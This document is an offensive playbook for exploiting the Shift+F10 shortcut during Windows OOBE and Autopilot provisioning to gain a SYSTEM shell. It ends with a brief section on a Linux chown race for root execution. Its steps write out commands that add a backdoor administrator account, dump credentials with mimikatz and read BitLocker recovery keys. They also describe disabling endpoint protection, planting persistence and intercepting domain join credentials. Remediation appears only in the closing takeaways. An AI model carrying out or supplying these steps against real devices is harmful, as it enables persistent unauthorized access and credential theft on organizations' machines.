# Windows Setup OOBE Shift+F10 Privilege Escalation and Provisioning Context Abuse

During Windows OOBE + enterprise provisioning (Autopilot), pressing Shift+F10 opens `cmd.exe` inheriting setup process's privileged context (SYSTEM or high-integrity Admin). Provides pre-enrollment persistence, security agent bypass, and credential interception before domain join completes.

## Indicators

- Device booting into Windows OOBE or automated provisioning enrollment screen
- Physical or remote console/KVM access available during provisioning window
- Enterprise provisioning w/ user interaction prompts during setup
- NOT using Self-Deploying Mode w/ TPM attestation (which eliminates OOBE screen)
- BitLocker not pre-provisioned before OOBE runs
- Provisioning network not isolated from corporate resources

---

## Exploitation

### Step 1: Intercept OOBE

Press **Shift+F10** at any point during OOBE/enrollment screen → cmd.exe opens as SYSTEM or high-integrity Admin.

### Step 2: Persist + Escalate

```cmd
whoami /priv
REM Shows SeDebugPrivilege, SeTakeOwnershipPrivilege, etc.

net user backdoor Password123! /add
net localgroup administrators backdoor /add
mimikatz "sekurlsa::logonpasswords"
```

Additional:
- Disable endpoint protection before security agents deploy
- Modify registry to weaken MDM-applied security policies
- Plant scheduled tasks/services surviving provisioning

### Step 3: Access Provisioning Resources

```cmd
manage-bde -protectors -get C:  REM Read BitLocker recovery keys (if not pre-provisioned)
REM Extract LAPS passwords if cached
REM Intercept domain join credentials/tokens during join process
REM Read MDM enrollment certs/tokens
REM Read corporate VPN configs staged during provisioning
```

### Step 4: Pre-Domain-Join Manipulation

- Modify device before domain join → bypass Group Policy enforcement applied post-join
- Capture/tamper w/ certificates issued during provisioning
- Alter MDM enrollment parameters before sealed

```cmd
whoami
REM NT AUTHORITY\SYSTEM

whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Provisioning\AutopilotSettings
ipconfig /all
net view \\dc.corp.example.com
```

---

## Related: Privileged Script chown Race Condition (Linux/Cloud)

Root-owned mount helper script: creates mount points from command-line args → `chown` on mount point dir → mounts CIFS/NFS share.

Attack: control mount point path → `chown` targets arbitrary dir (e.g., dir containing script itself) → user owns dir → replace script → root exec on next invocation.

Bypass path validation: symlinks, relative path components w/ `../`, TOCTOU race between validation check + `chown`/mount calls.

---

## Validation

1. Boot device into OOBE/provisioning enrollment screen
2. Press Shift+F10 → confirm cmd appears
3. `whoami /all` → confirm SYSTEM or admin context

```cmd
net user backdoor Password123! /add && net localgroup administrators backdoor /add
REM Verify account persists after provisioning completes:
net user backdoor
```

---

## Key Takeaways

- Shift+F10 during Windows Setup is by design — built-in troubleshooting shortcut; organizations assuming provisioning restrictions protect devices during OOBE are wrong
- Attack window = during provisioning, before security agents/Group Policy/domain join constraints applied → maximum post-exploitation flexibility
- BitLocker must be pre-provisioned; if BitLocker runs after OOBE, Shift+F10 shell reads unencrypted disk
- Self-Deploying Mode w/ TPM 2.0 attestation eliminates OOBE screen entirely → removes attack surface; primary remediation for automated enterprise deployments
- chown race (Linux): same logic — privileged process on user-controllable paths → TOCTOU → path control → root exec
